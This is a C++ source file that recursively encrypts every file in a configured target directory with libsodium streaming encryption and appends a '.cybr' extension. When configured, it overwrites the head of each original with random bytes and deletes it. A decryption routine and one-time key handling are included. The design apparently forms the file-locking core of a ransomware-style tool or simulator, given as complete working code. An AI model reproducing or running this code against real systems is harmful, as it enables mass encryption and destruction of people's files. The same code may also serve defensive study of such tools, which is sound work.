/**
 * @file file_ops.cpp
 * @brief File system operations and directory processing logic with chunked streaming.
 */

#include <iostream>
#include <fstream>
#include <vector>
#include <filesystem>
#include <algorithm>
#include <sodium.h>
#include "config.hpp"

/**
 * @namespace fs
 * @brief Alias for the standard filesystem library used for path and directory operations.
 */
namespace fs = std::filesystem;

/**
 * @namespace FileOps
 * @brief File system interactions for chunked stream processing and directory traversal.
 */
namespace FileOps
{
    /**
     * Chunk size set to 4 Megabytes (4 * 1024 * 1024 bytes).
     */
    const size_t CHUNK_SIZE = 4 * 1024 * 1024;

    /**
     * @brief Corrupts the first 2mb of a file with random bytes before deleting it.
     * @param path The path to the file to be securely shredded.
     */
    void secure_shred_head(const fs::path &path)
    {
        if (!fs::exists(path))
            return;

        unsigned long long file_size = fs::file_size(path);
        if (file_size == 0)
        {
            fs::remove(path);
            return;
        }

        // Open file in-place for binary read/write without truncating
        std::fstream file(path, std::ios::binary | std::ios::in | std::ios::out);
        if (!file.is_open())
            throw std::runtime_error("Cannot open file for secure shredding: " + path.string());

        // Target only the first 2MB or less if the file is smaller
        unsigned long long overwrite_size = std::min(file_size, static_cast<unsigned long long>(2 * 1024 * 1024));
        std::vector<unsigned char> shred_buf(overwrite_size);

        // Generate cryptographically secure random bytes using libsodium
        randombytes_buf(shred_buf.data(), overwrite_size);

        // Overwrite the header of the file
        file.seekp(0, std::ios::beg);
        file.write(reinterpret_cast<const char *>(shred_buf.data()), overwrite_size);
        file.flush();
        file.close();

        // Finally, remove the corrupted file from the filesystem
        fs::remove(path);
    }

    /**
     * Writes a string to a file (used for Base64 capsules).
     */
    void write_file(const fs::path &path, const std::string &data)
    {
        fs::path temp_path = path;
        temp_path += ".tmp";
        std::ofstream file(temp_path);
        file << data;
        file.close();
        if (!file)
            throw std::runtime_error("Cannot write to: " + path.string());
        fs::rename(temp_path, path);
    }

    /**
     * Reads file content as a string.
     */
    std::string read_file_as_string(const fs::path &path)
    {
        std::ifstream file(path);
        if (!file.is_open())
            throw std::runtime_error("Cannot open file: " + path.string());
        return std::string((std::istreambuf_iterator<char>(file)), std::istreambuf_iterator<char>());
    }

    /**
     * Processes all eligible files recursively for encryption using 4MB chunks (libsodium secretstream).
     */
    void process_encryption(const std::vector<unsigned char> &symkey)
    {
        fs::path target(Config::TARGET_DIR);
        if (!fs::exists(target))
            return;

        // Switched to recursive_directory_iterator to traverse into subfolders
        for (const auto &entry : fs::recursive_directory_iterator(target))
        {
            // Explicitly ensure it's a regular file before processing, ignoring directories and excluded extensions
            const std::string filename = entry.path().filename().string();
            const std::string encrypted_temp_suffix = Config::FILE_EXTENSION + ".part";
            if (!entry.is_regular_file() || entry.path().extension() == Config::FILE_EXTENSION ||
                entry.path().filename() == Config::EWK_FILENAME ||
                (filename.size() >= encrypted_temp_suffix.size() &&
                 filename.compare(filename.size() - encrypted_temp_suffix.size(), encrypted_temp_suffix.size(), encrypted_temp_suffix) == 0))
                continue;

            try
            {
                // Check if file exceeds the maximum size limit before processing
                unsigned long long current_size = fs::file_size(entry.path());
                if (current_size > Config::MAX_FILE_SIZE_BYTES)
                {
                    double size_in_gb = static_cast<double>(current_size) / (1024.0 * 1024.0 * 1024.0);
                    std::cerr << "[-] Skipped: " << entry.path().filename()
                              << " (" << size_in_gb << " GB) exceeds maximum size limit!\n";
                    continue;
                }

                std::ifstream in_file(entry.path(), std::ios::binary);
                if (!in_file.is_open())
                    throw std::runtime_error("Cannot open source file");

                fs::path out_path = entry.path();
                out_path += Config::FILE_EXTENSION;
                if (fs::exists(out_path))
                {
                    std::cerr << "[-] Skipped: " << entry.path().filename()
                              << " (encrypted destination already exists)\n";
                    continue;
                }

                fs::path temp_path = out_path;
                temp_path += ".part";
                if (fs::exists(temp_path))
                {
                    std::cerr << "[-] Skipped: " << entry.path().filename()
                              << " (temporary destination already exists)\n";
                    continue;
                }

                std::ofstream out_file(temp_path, std::ios::binary);
                if (!out_file.is_open())
                    throw std::runtime_error("Cannot create temporary encrypted file");

                // Initialize libsodium's secretstream state and header
                crypto_secretstream_xchacha20poly1305_state state;
                unsigned char header[crypto_secretstream_xchacha20poly1305_HEADERBYTES];
                crypto_secretstream_xchacha20poly1305_init_push(&state, header, symkey.data());

                // Write metadata header: [Libsodium Stream Header] + [MAGIC] + [VERSION]
                out_file.write((char *)header, sizeof(header));
                out_file.write(Config::MAGIC.c_str(), Config::MAGIC.length());
                out_file.write((char *)&Config::VERSION, 1);

                std::vector<unsigned char> buffer_in(CHUNK_SIZE);
                std::vector<unsigned char> buffer_out(CHUNK_SIZE + crypto_secretstream_xchacha20poly1305_ABYTES);
                unsigned long long out_len;

                // Stream encryption loop
                bool finished = false;
                while (!finished)
                {
                    in_file.read((char *)buffer_in.data(), CHUNK_SIZE);
                    std::streamsize bytes_read = in_file.gcount();
                    if (in_file.bad())
                        throw std::runtime_error("Could not read the source file");

                    // Determine if this is the final chunk of the file
                    unsigned char tag = (in_file.peek() == EOF) ? crypto_secretstream_xchacha20poly1305_TAG_FINAL
                                                                : crypto_secretstream_xchacha20poly1305_TAG_MESSAGE;

                    if (crypto_secretstream_xchacha20poly1305_push(&state, buffer_out.data(), &out_len,
                                                                   buffer_in.data(), bytes_read,
                                                                   NULL, 0, tag) != 0)
                    {
                        throw std::runtime_error("Stream encryption failed");
                    }

                    out_file.write((char *)buffer_out.data(), out_len);
                    finished = (tag == crypto_secretstream_xchacha20poly1305_TAG_FINAL);
                }

                in_file.close();
                out_file.close();
                if (!out_file)
                    throw std::runtime_error("Could not write the encrypted file (disk full?)");

                // Publish the completed ciphertext without overwriting an existing file.
                fs::rename(temp_path, out_path);

                // Shred the original file header before deletion if configured
                if (Config::REMOVE_ORIGINAL_FILES)
                    secure_shred_head(entry.path());

                std::cout << "[+] Encrypted: " << entry.path().filename() << "\n";
            }
            catch (const std::exception &e)
            {
                std::error_code ignored;
                fs::path failed_temp = entry.path();
                failed_temp += Config::FILE_EXTENSION + ".part";
                fs::remove(failed_temp, ignored);
                std::cerr << "[-] Failed: " << entry.path().filename() << " (" << e.what() << ")\n";
            }
        }
    }

    /**
     * Processes all .cybr files recursively for decryption using 4MB chunks (libsodium secretstream).
     */
    bool process_decryption(const std::vector<unsigned char> &symkey, const std::string &only)
    {
        fs::path target(Config::TARGET_DIR);
        if (!fs::exists(target))
            return false;

        size_t decrypted = 0;
        size_t failed = 0;

        // Switched to recursive_directory_iterator to traverse into subfolders
        for (const auto &entry : fs::recursive_directory_iterator(target))
        {
            // Explicitly ensure it's a regular file and has the correct extension before processing
            if (!entry.is_regular_file() || entry.path().extension() != Config::FILE_EXTENSION)
                continue;

            // A single file was asked for: accept its name with or without the extension
            if (!only.empty())
            {
                const fs::path relative = fs::relative(entry.path(), target);
                fs::path plain = relative;
                plain.replace_extension("");
                if (relative != fs::path(only) && plain != fs::path(only))
                    continue;
            }

            fs::path temp_path;
            try
            {
                std::ifstream in_file(entry.path(), std::ios::binary);
                if (!in_file.is_open())
                    throw std::runtime_error("Cannot open encrypted file");

                // Initialize state and read the stream header
                crypto_secretstream_xchacha20poly1305_state state;
                unsigned char header[crypto_secretstream_xchacha20poly1305_HEADERBYTES];
                in_file.read((char *)header, sizeof(header));

                if (in_file.gcount() != sizeof(header))
                    throw std::runtime_error("Invalid or missing stream header");

                if (crypto_secretstream_xchacha20poly1305_init_pull(&state, header, symkey.data()) != 0)
                    throw std::runtime_error("Invalid stream header authentication");

                // Read and validate original metadata [MAGIC] + [VERSION]
                std::vector<char> magic_buf(Config::MAGIC.length());
                in_file.read(magic_buf.data(), static_cast<std::streamsize>(magic_buf.size()));
                if (in_file.gcount() != static_cast<std::streamsize>(magic_buf.size()))
                    throw std::runtime_error("Truncated metadata header");

                unsigned char version_val = 0;
                in_file.read(reinterpret_cast<char *>(&version_val), 1);
                if (in_file.gcount() != 1)
                    throw std::runtime_error("Missing metadata version");

                if (std::string(magic_buf.data(), magic_buf.size()) != Config::MAGIC || version_val != Config::VERSION)
                    throw std::runtime_error("Metadata header mismatch (Integrity error)");

                fs::path out_path = entry.path();
                out_path.replace_extension(""); // Remove .cybr
                // Decrypt into a temporary file, renamed only if everything checks out
                if (fs::exists(out_path))
                    throw std::runtime_error("A file with the decrypted name already exists");
                temp_path = out_path;
                temp_path += ".part";
                std::ofstream out_file(temp_path, std::ios::binary);
                if (!out_file.is_open())
                    throw std::runtime_error("Cannot create decrypted destination file");

                // Input buffer needs space for the cipher chunk + authentication tag overhead
                std::vector<unsigned char> buffer_in(CHUNK_SIZE + crypto_secretstream_xchacha20poly1305_ABYTES);
                std::vector<unsigned char> buffer_out(CHUNK_SIZE);
                unsigned long long out_len;
                unsigned char tag = 0;

                // Stream decryption loop
                while (in_file.good())
                {
                    // Read expected ciphertext block size
                    in_file.read((char *)buffer_in.data(), CHUNK_SIZE + crypto_secretstream_xchacha20poly1305_ABYTES);
                    std::streamsize bytes_read = in_file.gcount();
                    if (bytes_read == 0)
                        break;

                    if (crypto_secretstream_xchacha20poly1305_pull(&state, buffer_out.data(), &out_len, &tag,
                                                                   buffer_in.data(), bytes_read,
                                                                   NULL, 0) != 0)
                    {
                        throw std::runtime_error("Stream decryption failed (Auth/Integrity error)");
                    }

                    out_file.write((char *)buffer_out.data(), out_len);

                    if (tag == crypto_secretstream_xchacha20poly1305_TAG_FINAL)
                        break; // End of secure stream reached successfully
                }

                in_file.close();
                out_file.close();
                if (tag != crypto_secretstream_xchacha20poly1305_TAG_FINAL)
                    throw std::runtime_error("Encrypted file is truncated");
                if (!out_file)
                    throw std::runtime_error("Could not write the decrypted file (disk full?)");

                fs::rename(temp_path, out_path);
                fs::remove(entry.path());
                ++decrypted;
                std::cout << "[+] Decrypted: " << out_path.filename() << "\n";
            }
            catch (const std::exception &e)
            {
                ++failed;
                std::error_code ignored;
                if (!temp_path.empty())
                    fs::remove(temp_path, ignored);
                std::cerr << "[-] Integrity error: " << entry.path().filename() << " (" << e.what() << ")\n";
            }
        }

        if (decrypted == 0 && failed == 0)
            std::cerr << "[-] No matching encrypted file found.\n";

        // The key may only be destroyed if something was decrypted and nothing failed
        return failed == 0 && decrypted > 0;
    }
}
